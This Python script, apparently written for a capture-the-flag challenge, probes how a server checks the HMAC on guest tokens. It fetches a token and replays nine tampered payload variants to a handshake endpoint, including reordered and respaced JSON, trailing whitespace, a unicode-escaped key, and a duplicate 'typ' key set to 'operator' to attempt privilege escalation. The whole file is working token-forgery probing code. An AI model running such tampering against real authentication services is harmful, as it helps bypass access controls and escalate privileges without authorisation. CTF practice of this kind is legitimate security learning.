#!/usr/bin/env python3
"""Does the server verify the token HMAC over raw payload bytes or normalized JSON?"""
import sys, json, base64, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives import serialization

def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()
def mkpub():
    priv = ec.generate_private_key(ec.SECP256R1())
    return base64.b64encode(priv.public_key().public_bytes(
        serialization.Encoding.X962, serialization.PublicFormat.UncompressedPoint)).decode()

def hs(tok):
    return gw.http_post_json("/api/transport/handshake", {"guest_token": tok, "client_pub": mkpub()})

def main():
    st, hd, b = gw.http_post_json("/api/session", {})
    tok = json.loads(b)["guest_token"]
    P, S = tok.split(".")
    payload = base64.urlsafe_b64decode(P + "=" * (-len(P) % 4))
    claims = json.loads(payload)
    print("claims", claims, flush=True)
    time.sleep(0.6)

    variants = {
        "baseline": P + "." + S,
        "respace": b64u(json.dumps(claims, separators=(", ", ": ")).encode()) + "." + S,
        "reorder": b64u(json.dumps({"sub": claims["sub"], "typ": claims["typ"], "iat": claims["iat"]}, separators=(",", ":")).encode()) + "." + S,
        "trailing_nl": b64u(payload + b"\n") + "." + S,
        "trailing_space": b64u(payload + b" ") + "." + S,
        "u_typ": b64u(payload.replace(b'"typ"', b'"\\u0074yp"')) + "." + S,
        "dup_guest_typ": b64u(payload.replace(b'{"typ":"guest",', b'{"typ":"guest","typ":"guest",')) + "." + S,
        "dup_operator_typ": b64u(payload.replace(b'{"typ":"guest",', b'{"typ":"guest","typ":"operator",')) + "." + S,
        "add_field": b64u(payload[:-1] + b',"x":1}') + "." + S,
    }
    for name, t in variants.items():
        st, hd, b = hs(t)
        print(name, "=>", st, b[:120], flush=True)
        time.sleep(0.8)

if __name__ == '__main__':
    main()
